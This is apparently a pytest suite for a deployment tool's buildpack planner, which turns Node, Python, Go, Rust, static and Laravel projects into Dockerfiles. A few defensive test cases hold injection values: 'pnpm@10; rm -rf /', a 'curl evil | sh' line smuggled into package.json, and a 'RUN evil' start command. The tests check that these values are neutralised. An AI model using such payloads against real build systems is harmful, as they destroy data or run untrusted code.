import json

import pytest
from vpspilot_agent import buildpacks, deploy, native


def make(tmp_path, files: dict[str, str]):
    for rel, content in files.items():
        path = tmp_path / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(content)
    return str(tmp_path)


def cmd_of(dockerfile: str) -> str:
    line = next(x for x in dockerfile.splitlines() if x.startswith("CMD "))
    return json.loads(line[4:])[-1]


def runs(dockerfile: str) -> list[str]:
    return [
        json.loads(x[4:])[-1] for x in dockerfile.splitlines() if x.startswith("RUN [")
    ]


def pkg(**data):
    return json.dumps(data)


# ---------------------------------------------------------------------------
# Node.js
# ---------------------------------------------------------------------------


def test_next_with_pnpm_and_node_version(tmp_path):
    root = make(
        tmp_path,
        {
            "package.json": pkg(
                scripts={"build": "next build", "start": "next start"},
                dependencies={"next": "15", "react": "19"},
                engines={"node": "20.x"},
            ),
            "pnpm-lock.yaml": "",
        },
    )
    plan = buildpacks.plan(root)
    assert plan.stack == "Next.js · pnpm 10 · Node 20"
    assert plan.dockerfile.startswith("FROM node:20-bookworm-slim")
    assert "corepack" not in plan.dockerfile
    assert runs(plan.dockerfile) == [
        "npm install -g pnpm@10",
        "HUSKY=0 NODE_ENV=development pnpm install --frozen-lockfile",
        "pnpm run build",
    ]
    assert cmd_of(plan.dockerfile) == "pnpm run start"


NEXT_APP = pkg(
    scripts={"build": "next build", "start": "next start"}, dependencies={"next": "16"}
)


@pytest.mark.parametrize(
    ("files", "version", "label"),
    [
        # packageManager wins, with corepack's integrity suffix dropped.
        (
            {
                "package.json": pkg(
                    packageManager="pnpm@9.15.4+sha512.abc",
                    scripts={"start": "next start"},
                ),
                "pnpm-lock.yaml": "lockfileVersion: '9.0'\n",
            },
            "9.15.4",
            "pnpm 9",
        ),
        # Otherwise the lockfile format decides.
        ({"pnpm-lock.yaml": "lockfileVersion: '9.0'\n\nsettings:\n"}, "10", "pnpm 10"),
        ({"pnpm-lock.yaml": "lockfileVersion: '6.0'\n"}, "8", "pnpm 8"),
        ({"pnpm-lock.yaml": "lockfileVersion: 5.4\n"}, "7", "pnpm 7"),
        ({"pnpm-lock.yaml": "lockfileVersion: '12.0'\n"}, "", "pnpm"),
        # pnpm 11's allowBuilds setting: the project is on 11 or later.
        (
            {
                "pnpm-lock.yaml": "lockfileVersion: '9.0'\n",
                "pnpm-workspace.yaml": "allowBuilds:\n  sharp: false\n",
            },
            "",
            "pnpm",
        ),
        # pnpm 10's setting keeps it on 10 (the syncdb case).
        (
            {
                "pnpm-lock.yaml": "lockfileVersion: '9.0'\n",
                "pnpm-workspace.yaml": "ignoredBuiltDependencies:\n  - sharp\n",
            },
            "10",
            "pnpm 10",
        ),
        # Anything but a version number in packageManager is ignored.
        (
            {
                "package.json": pkg(
                    packageManager="pnpm@10; rm -rf /", scripts={"start": "next start"}
                ),
                "pnpm-lock.yaml": "lockfileVersion: '6.0'\n",
            },
            "8",
            "pnpm 8",
        ),
    ],
)
def test_pnpm_version_follows_the_project(tmp_path, files, version, label):
    root = make(tmp_path, {"package.json": NEXT_APP, **files})
    plan = buildpacks.plan(root)
    assert plan.manager_version == version
    assert label in plan.stack.split(" · ")
    assert runs(plan.dockerfile)[0] == f"npm install -g pnpm@{version or 'latest'}"


def test_pnpm_version_read_from_a_large_lockfile(tmp_path):
    lock = "lockfileVersion: '6.0'\n" + "x" * (buildpacks.MAX_FILE + 10)
    root = make(tmp_path, {"package.json": NEXT_APP, "pnpm-lock.yaml": lock})
    assert buildpacks.plan(root).manager_version == "8"


def test_native_steps_install_the_projects_pnpm(tmp_path):
    root = make(
        tmp_path,
        {"package.json": NEXT_APP, "pnpm-lock.yaml": "lockfileVersion: '9.0'\n"},
    )
    title, command = native._steps(buildpacks.plan(root), "")[0]
    assert title == "Installing pnpm 10"
    assert "corepack" not in command
    assert command.endswith('npm install -g --prefix "$HOME/.local" pnpm@10')


def test_native_steps_create_the_corepack_directory_for_yarn(tmp_path):
    root = make(tmp_path, {"package.json": NEXT_APP, "yarn.lock": ""})
    title, command = native._steps(buildpacks.plan(root), "")[0]
    assert title == "Enabling yarn"
    assert command.startswith('mkdir -p "$HOME/.local/bin" && corepack enable')


def test_explains_unapproved_pnpm_build_scripts():
    tail = [
        "Error: ERR_PNPM_IGNORED_BUILDS",
        "  ╰─▶ Ignored build scripts: sharp@0.34.5",
    ]
    assert "pnpm approve-builds" in buildpacks.explain(tail)
    assert buildpacks.explain(["npm error code E404"]) is None


def test_express_without_scripts_uses_main(tmp_path):
    root = make(
        tmp_path,
        {
            "package.json": pkg(main="src/server.js", dependencies={"express": "4"}),
            "package-lock.json": "{}",
            "src/server.js": "",
        },
    )
    plan = buildpacks.plan(root)
    assert plan.stack == "Express · npm · Node 22"
    assert runs(plan.dockerfile) == [
        "HUSKY=0 NODE_ENV=development npm ci --include=dev"
    ]
    assert cmd_of(plan.dockerfile) == "node src/server.js"


def test_vite_spa_is_served_statically(tmp_path):
    root = make(
        tmp_path,
        {
            "package.json": pkg(
                scripts={
                    "dev": "vite",
                    "build": "vite build",
                    "preview": "vite preview",
                },
                devDependencies={"vite": "6"},
            ),
            "yarn.lock": "",
        },
    )
    plan = buildpacks.plan(root)
    assert plan.stack.startswith("Vite · yarn")
    assert "npm install -g serve@14" in runs(plan.dockerfile)
    assert cmd_of(plan.dockerfile).startswith("serve -s")


def test_bun(tmp_path):
    root = make(
        tmp_path,
        {
            "package.json": pkg(
                scripts={"start": "bun run index.ts"}, dependencies={"hono": "4"}
            ),
            "bun.lock": "",
        },
    )
    plan = buildpacks.plan(root)
    assert plan.dockerfile.startswith("FROM oven/bun:1")
    assert plan.stack == "Hono · Bun"
    assert cmd_of(plan.dockerfile) == "bun run start"


def test_node_without_entry_point_explains(tmp_path):
    root = make(tmp_path, {"package.json": pkg(dependencies={"lodash": "4"})})
    with pytest.raises(buildpacks.Unsupported, match="start"):
        buildpacks.plan(root)


def test_procfile_and_overrides_win(tmp_path):
    root = make(
        tmp_path,
        {
            "package.json": pkg(scripts={"start": "node a.js"}),
            "Procfile": "web: node server.js --port $PORT\nworker: node worker.js\n",
        },
    )
    assert cmd_of(buildpacks.plan(root).dockerfile) == "node server.js --port $PORT"
    plan = buildpacks.plan(
        root, build_command="npm run compile", start_command="node dist/main.js"
    )
    assert "npm run compile" in runs(plan.dockerfile)
    assert cmd_of(plan.dockerfile) == "node dist/main.js"


# ---------------------------------------------------------------------------
# Python
# ---------------------------------------------------------------------------


def test_fastapi_finds_the_app_object(tmp_path):
    root = make(
        tmp_path,
        {
            "requirements.txt": "fastapi\npydantic\n",
            "app/main.py": "from fastapi import FastAPI\n\napi: FastAPI = FastAPI(title='x')\n",
            ".python-version": "3.11.9\n",
        },
    )
    plan = buildpacks.plan(root)
    assert plan.stack == "FastAPI · pip · Python 3.11"
    assert plan.dockerfile.startswith("FROM python:3.11-slim")
    # uvicorn wasn't in requirements, so it is added.
    assert runs(plan.dockerfile) == [
        "pip install -r requirements.txt && pip install uvicorn"
    ]
    assert (
        cmd_of(plan.dockerfile)
        == 'uvicorn app.main:api --host 0.0.0.0 --port "${PORT:-8000}"'
    )


def test_django_with_poetry(tmp_path):
    root = make(
        tmp_path,
        {
            "pyproject.toml": '[project]\nname = "x"\nrequires-python = ">=3.10"\ndependencies = ["django", "gunicorn"]\n',
            "poetry.lock": "",
            "manage.py": "",
            "mysite/wsgi.py": "",
        },
    )
    plan = buildpacks.plan(root)
    assert plan.stack == "Django · Poetry · Python 3.12"
    assert "gunicorn mysite.wsgi:application" in cmd_of(plan.dockerfile)
    assert "pip install gunicorn" not in plan.dockerfile
    assert "python manage.py collectstatic --noinput" in runs(plan.dockerfile)[-1]


def test_flask_factory_with_uv(tmp_path):
    root = make(
        tmp_path,
        {
            "pyproject.toml": '[project]\nname = "x"\ndependencies = ["flask"]\n',
            "uv.lock": "",
            "app.py": "from flask import Flask\n\ndef create_app():\n    return Flask(__name__)\n",
        },
    )
    plan = buildpacks.plan(root)
    assert (
        "uv sync --frozen --no-dev && uv pip install --python .venv gunicorn"
        in runs(plan.dockerfile)[0]
    )
    assert "ENV PATH=/app/.venv/bin:$PATH" in plan.dockerfile
    assert cmd_of(plan.dockerfile).startswith('gunicorn "app:create_app()"')


def test_python_needs_a_way_to_start(tmp_path):
    root = make(tmp_path, {"requirements.txt": "requests\n"})
    with pytest.raises(buildpacks.Unsupported, match="Procfile"):
        buildpacks.plan(root)


# ---------------------------------------------------------------------------
# Go, Rust, static
# ---------------------------------------------------------------------------


def test_go_cmd_package_multi_stage(tmp_path):
    root = make(
        tmp_path,
        {
            "go.mod": "module example.com/x\n\ngo 1.22.3\n",
            "cmd/api/main.go": "package main\nfunc main() {}\n",
            "internal/x.go": "package internal\n",
        },
    )
    plan = buildpacks.plan(root)
    assert plan.stack == "Go 1.22"
    assert "FROM golang:1.22-bookworm AS build" in plan.dockerfile
    assert "go build -trimpath -o /out/app ./cmd/api" in runs(plan.dockerfile)[0]
    assert plan.dockerfile.rstrip().endswith('CMD ["app"]')


def test_rust(tmp_path):
    root = make(
        tmp_path, {"Cargo.toml": '[package]\nname = "my-api"\nversion = "0.1.0"\n'}
    )
    plan = buildpacks.plan(root)
    assert "cp target/release/my-api /out/app" in plan.dockerfile


def test_static_site(tmp_path):
    root = make(tmp_path, {"index.html": "<h1>hi</h1>"})
    plan = buildpacks.plan(root)
    assert plan.stack == "Static site"
    assert plan.dockerfile.startswith("FROM busybox:stable")


def test_unknown_project_lists_what_it_found(tmp_path):
    root = make(tmp_path, {"Gemfile": "", "config.ru": ""})
    with pytest.raises(buildpacks.Unsupported, match="Gemfile"):
        buildpacks.plan(root)


# ---------------------------------------------------------------------------
# Safety
# ---------------------------------------------------------------------------


def test_untrusted_values_cannot_inject_dockerfile_lines(tmp_path):
    root = make(
        tmp_path,
        {
            "package.json": pkg(main="x.js\nRUN curl evil | sh", dependencies={}),
            "index.js": "",
        },
    )
    plan = buildpacks.plan(root)
    assert cmd_of(plan.dockerfile) == "node index.js"
    # Commands are JSON-encoded, so quotes and $ can't break out.
    plan = buildpacks.plan(root, start_command='node a.js "]\nRUN evil')
    lines = plan.dockerfile.splitlines()
    assert not any(line.startswith("RUN evil") for line in lines)
    assert cmd_of(plan.dockerfile) == 'node a.js "]\nRUN evil'


def test_files_outside_the_checkout_are_ignored(tmp_path):
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "package.json").write_text(pkg(scripts={"start": "x"}))
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "package.json").symlink_to(outside / "package.json")
    (repo / "index.html").write_text("")
    # The symlinked package.json is not trusted; it's treated as a static site.
    assert buildpacks.plan(str(repo)).stack == "Static site"


def test_secret_env_values_are_not_build_args():
    spec = deploy.validate(
        {
            "app": "shop",
            "deployment_id": "0" * 32,
            "source": {"type": "git", "url": "https://x.io/a", "ref": "main"},
            "container_port": 3000,
            "host_port": 20000,
            "env": {"NEXT_PUBLIC_URL": "https://x", "TOKEN": "secret", "PORT": "3000"},
            "secret_keys": ["TOKEN"],
            "start_command": "node server.js",
        }
    )
    assert spec["start_command"] == "node server.js" and spec["build_command"] is None
    with pytest.raises(deploy.Rejected):
        deploy.validate({**spec, "start_command": "a\nb"})


def test_node_builds_get_dev_dependencies_even_in_production(tmp_path):
    """NODE_ENV=production in the app's variables used to make npm skip
    devDependencies, so a "prepare": "husky" script failed to install."""
    (tmp_path / "package.json").write_text(
        pkg(
            scripts={"prepare": "husky", "start": "node index.js"},
            devDependencies={"husky": "9"},
        )
    )
    (tmp_path / "package-lock.json").write_text("{}")
    plan = buildpacks.plan(str(tmp_path), build_args=["NODE_ENV"])
    assert plan.install == "HUSKY=0 NODE_ENV=development npm ci --include=dev"
    assert "ARG NODE_ENV" in plan.dockerfile


# ---------------------------------------------------------------------------
# Laravel
# ---------------------------------------------------------------------------

LARAVEL = {
    "composer.json": json.dumps(
        {
            "require": {
                "php": "^8.3",
                "laravel/framework": "^13.0",
                "ext-imagick": "*",
                "ext-mbstring": "*",
            }
        }
    ),
    "artisan": "#!/usr/bin/env php\n",
    "package.json": pkg(scripts={"build": "vite build"}, devDependencies={"vite": "7"}),
    "package-lock.json": "{}",
    "bootstrap/app.php": "<?php\nreturn Application::configure()\n"
    "    ->withMiddleware(function ($middleware) {})\n    ->create();\n",
}


def test_laravel_is_built_with_php_and_its_assets(tmp_path):
    plan = buildpacks.plan(make(tmp_path, LARAVEL))
    text = plan.dockerfile
    assert plan.stack == "Laravel 13 · PHP 8.4" and plan.kind == "php"
    assert text.startswith("FROM dunglas/frankenphp:1-php8.4-bookworm AS php\n")
    install = next(x for x in text.splitlines() if x.startswith("RUN install-php"))
    # The project's own extensions, minus the ones PHP already has.
    assert "imagick" in install and "pdo_pgsql" in install and "mbstring" not in install
    assert "FROM node:22-bookworm-slim AS assets" in text
    assert "COPY --from=assets /app/public /app/public" in text
    assert runs(text)[:2] == [
        "composer install --no-dev --prefer-dist --optimize-autoloader --no-progress",
        "HUSKY=0 NODE_ENV=development npm ci --include=dev",
    ]
    assert "npm run build" in runs(text)
    assert "USER www-data" in text and "HEALTHCHECK NONE" in text
    assert cmd_of(text).endswith(
        'frankenphp php-server --root public/ --listen ":${PORT:-8000}"'
    )
    # Laravel 11+ that doesn't trust the proxy builds http:// links behind HTTPS.
    assert len(plan.notes) == 1 and "trustProxies" in plan.notes[0]


def test_laravel_wins_over_its_package_json_and_takes_overrides(tmp_path):
    files = {
        "composer.json": json.dumps({"require": {"php": "~8.2.0"}}),
        "artisan": "",
        "bootstrap/app.php": "->withMiddleware(fn ($m) => $m->trustProxies(at: '*'))",
    }
    octane = "php artisan octane:start --server=frankenphp --port=$PORT"
    plan = buildpacks.plan(make(tmp_path, files), start_command=octane)
    assert plan.stack == "Laravel · PHP 8.2" and plan.notes == []
    assert "AS assets" not in plan.dockerfile and cmd_of(plan.dockerfile) == octane


@pytest.mark.parametrize(
    ("constraint", "version"),
    [
        ("^8.2", "8.4"),
        (">=8.1", "8.4"),
        ("~8.2.0", "8.2"),
        ("8.3.*", "8.3"),
        (">=8.1 <8.4", "8.3"),
        ("^8.5", "8.5"),
        ("^7.4 || ^8.1", "8.4"),
        ("^7.4", "8.2"),
        ("^8.6", "8.6"),
        ("^9.0", "8.6"),
        ("", "8.4"),
    ],
)
def test_php_version_follows_composer_json(constraint, version):
    assert buildpacks._php_version(constraint) == version


def test_php_projects_other_than_laravel_need_a_dockerfile(tmp_path):
    root = make(tmp_path, {"composer.json": "{}", "package.json": pkg(main="x.js")})
    with pytest.raises(buildpacks.Unsupported, match="Laravel"):
        buildpacks.plan(root)


def test_explains_composer_wanting_another_php():
    tail = [
        "Root composer.json requires php ^8.3 but your php version (8.2.28) "
        "does not satisfy that requirement."
    ]
    assert "composer.json" in buildpacks.explain(tail)
